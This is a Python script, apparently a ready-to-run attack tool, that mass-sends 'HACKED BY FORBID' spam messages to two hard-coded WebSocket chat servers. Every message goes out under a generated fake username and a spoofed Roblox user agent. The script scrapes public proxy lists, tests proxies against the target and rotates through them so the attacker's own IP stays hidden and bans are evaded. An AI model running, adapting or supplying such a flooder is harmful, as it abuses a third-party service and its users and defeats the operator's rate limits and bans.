import asyncio
import json
import logging
import os
import random
import string
import sys
import time
import uuid
from urllib.parse import quote

import aiohttp

# silence noisy library tracebacks
logging.getLogger("aiohttp").setLevel(logging.CRITICAL)
logging.getLogger("asyncio").setLevel(logging.CRITICAL)

# ===== CONFIG =====
MESSAGE = os.environ.get("NP_MESSAGE", "HACKED BY FORBID, DISCORD: forbidking")
WORKERS = int(os.environ.get("NP_WORKERS", "20"))

PROXY_SOURCES = [
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://raw.githubusercontent.com/komutan234/Proxy-List-Free/main/proxies/http.txt",
    "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&protocol=http&proxy_format=ipport&format=text&timeout=10000",
]

SERVER_A = "wss://server1.vpacc1122.workers.dev/ws"
SERVER_B = "wss://server2-dot.guys30341.workers.dev/ws"
HEADERS = {"User-Agent": "Roblox/WinInet"}

DISPLAYS = [
    "🟥FORB1D🟥", "🚨FORB1D🚨", "⬛FORB1D⬛", "⚠️FORB1D⚠️",
    "🟨FORB1D🟨", "🔴FORB1D🔴", "🟥FORB1D🟥", "🟥FORB1D🟥", "🟥FORB1D🟥",
]

_ADJ = ["dark","real","king","xd","itz","pro","ultra","shadow","crimson","frost",
        "neon","cyber","nova","wild","iron","lazy","toxic","silent","happy","dead",
        "cool","epic","mad","big","red","gold","evil","swift","vivid","rapid"]
_NOUN = ["tiger","wolf","ghost","blade","storm","fire","moon","star","night","knight",
         "hunter","sniper","gamer","boss","raptor","ember","byte","void","zero","pixel",
         "reaper","viper","hawk","skull","fox","bear","lion","panda","dragon","phoenix"]

def gen_username():
    s = random.randint(0, 6)
    if s == 0:
        return f"{random.choice(_ADJ)}{random.choice(_NOUN)}_{random.randint(100,99999)}"
    if s == 1:
        return f"xX_{random.choice(_ADJ).title()}{random.randint(10,9999)}_Xx"
    if s == 2:
        return f"{random.choice(_ADJ)}_{random.choice(_NOUN)}{random.randint(1,999)}"
    if s == 3:
        a = ''.join(random.choices(string.ascii_lowercase, k=random.randint(4, 8)))
        return f"{a}{random.randint(10,99999)}"
    if s == 4:
        a = random.choice(_ADJ).replace('a','4').replace('e','3').replace('i','1').replace('o','0')
        return f"{a}_{random.choice(_NOUN)}{random.randint(1,99)}"
    if s == 5:
        return f"{random.choice(_ADJ).title()}{random.choice(_NOUN).title()}Xx"
    names = ["jake","alex","mike","john","lily","emma","sara","noah","maya","ryan"]
    return f"{random.choice(names)}{random.randint(10,9999)}"

def ws_url(username, job_id):
    base = SERVER_A if int(time.time() // 43200) % 2 == 0 else SERVER_B
    return f"{base}?username={quote(username)}&jobId={quote(job_id, safe='')}"

# ===== PROXY POOL (GLOBAL — mutated in place) =====
PROXIES = []
PROXY_FAILS = {}
PROXY_IDX = 0
PROXY_LOCK = asyncio.Lock()
STATS = {"ok": 0, "fail": 0, "t0": time.time()}


async def get_proxy():
    global PROXY_IDX
    async with PROXY_LOCK:
        if not PROXIES:
            return None
        p = PROXIES[PROXY_IDX % len(PROXIES)]
        PROXY_IDX += 1
        return p


async def fetch_candidates(session):
    raw = set()

    async def one(url):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=10)) as r:
                if r.status != 200:
                    return
                text = await r.text()
                for line in text.splitlines():
                    line = line.strip()
                    if not line or line.startswith("#"):
                        continue
                    if line.startswith("http://"):
                        raw.add(line)
                    elif "://" in line:
                        continue  # skip socks for aiohttp native proxy
                    elif ":" in line:
                        raw.add("http://" + line)
        except Exception:
            pass

    await asyncio.gather(*[one(u) for u in PROXY_SOURCES])
    return list(raw)


async def validate_proxies(session, candidates, target_url, concurrency=150):
    sem = asyncio.Semaphore(concurrency)
    alive = []

    async def test(proxy):
        async with sem:
            try:
                async with session.ws_connect(
                    target_url,
                    headers=HEADERS,
                    proxy=proxy,
                    timeout=4.5,
                    autoping=False,
                ) as ws:
                    return proxy
            except Exception:
                return None

    results = await asyncio.gather(*[test(p) for p in candidates])
    for r in results:
        if r:
            alive.append(r)
    return alive


async def refresh_proxies(first_run=False):
    global PROXIES
    timeout = aiohttp.ClientTimeout(total=6, connect=4, sock_connect=4, sock_read=4)
    connector = aiohttp.TCPConnector(limit=0, force_close=True)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector, trust_env=False) as session:
        raw = await fetch_candidates(session)
        known = set(PROXIES)
        fresh = [p for p in raw if p not in known]
        random.shuffle(fresh)

        target_url = ws_url("test", "test")
        need = max(40, WORKERS * 2)
        alive_new = []
        idx = 0
        chunk = 400
        while idx < len(fresh) and (len(PROXIES) + len(alive_new)) < need and idx < 2400:
            batch = fresh[idx:idx + chunk]
            idx += chunk
            got = await validate_proxies(session, batch, target_url)
            alive_new.extend(got)
            print(
                f"[proxies] tested {idx} candidates -> alive new={len(got)} "
                f"(total alive ~{len(PROXIES)+len(alive_new)})",
                flush=True,
            )
            if got:
                async with PROXY_LOCK:
                    PROXIES[:] = list(dict.fromkeys(PROXIES + got))
            if len(PROXIES) >= need:
                break

    print(
        f"[proxies] pool refreshed: {len(PROXIES)} live proxies "
        f"(from {len(raw)} raw candidates)",
        flush=True,
    )


# ===== WORKER =====
WS_SESSION = None


async def worker(worker_id):
    while True:
        proxy = await get_proxy()
        if not proxy:
            await asyncio.sleep(1.5)
            continue

        username = gen_username()
        job_id = str(uuid.uuid4())
        display = random.choice(DISPLAYS)
        url = ws_url(username, job_id)

        try:
            async with WS_SESSION.ws_connect(
                url,
                headers=HEADERS,
                proxy=proxy,
                timeout=5,
                autoping=False,
                max_msg_size=1024 * 1024,
            ) as ws:
                payload = json.dumps(
                    {
                        "message": MESSAGE,
                        "type": "send",
                        "jobId": job_id,
                        "recipient": "",
                        "displayName": display,
                    },
                    separators=(",", ":"),
                    ensure_ascii=False,
                )
                await ws.send_str(payload)
                await ws.close()
            STATS["ok"] += 1
            PROXY_FAILS[proxy] = 0
        except Exception:
            STATS["fail"] += 1
            PROXY_FAILS[proxy] = PROXY_FAILS.get(proxy, 0) + 1
            if PROXY_FAILS[proxy] >= 3:
                async with PROXY_LOCK:
                    if proxy in PROXIES:
                        PROXIES.remove(proxy)
                PROXY_FAILS.pop(proxy, None)
            await asyncio.sleep(0.25)

        await asyncio.sleep(random.uniform(0.01, 0.05))


async def stats_loop():
    while True:
        await asyncio.sleep(5)
        el = time.time() - STATS["t0"]
        rate = STATS["ok"] / el if el > 0 else 0
        print(
            f"[stats] ok={STATS['ok']} fail={STATS['fail']} "
            f"{rate:.1f}/s ({rate*60:.0f}/min) | proxies={len(PROXIES)}",
            flush=True,
        )
        if len(PROXIES) < max(8, WORKERS // 2):
            asyncio.create_task(refresh_proxies())


async def main():
    global WS_SESSION
    print(f"[*] message={MESSAGE!r} workers={WORKERS}", flush=True)

    # initial proxy load — loop until we have at least some live proxies
    for attempt in range(5):
        await refresh_proxies(first_run=True)
        if PROXIES:
            break
        print("[proxies] none alive yet — retrying in 8s...", flush=True)
        await asyncio.sleep(8)

    if not PROXIES:
        print("[!] still no proxies — waiting for refresh instead of burning direct IP", flush=True)

    connector = aiohttp.TCPConnector(limit=0, force_close=True)
    timeout = aiohttp.ClientTimeout(total=8, connect=5, sock_connect=5, sock_read=5)
    WS_SESSION = aiohttp.ClientSession(timeout=timeout, connector=connector, trust_env=False)

    workers = [asyncio.create_task(worker(i)) for i in range(WORKERS)]
    stats = asyncio.create_task(stats_loop())

    async def refresh_loop():
        while True:
            await asyncio.sleep(180)
            await refresh_proxies()

    refresh_task = asyncio.create_task(refresh_loop())

    try:
        await asyncio.gather(*workers)
    finally:
        stats.cancel()
        refresh_task.cancel()
        await WS_SESSION.close()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] stopped", flush=True)
        sys.exit(0)
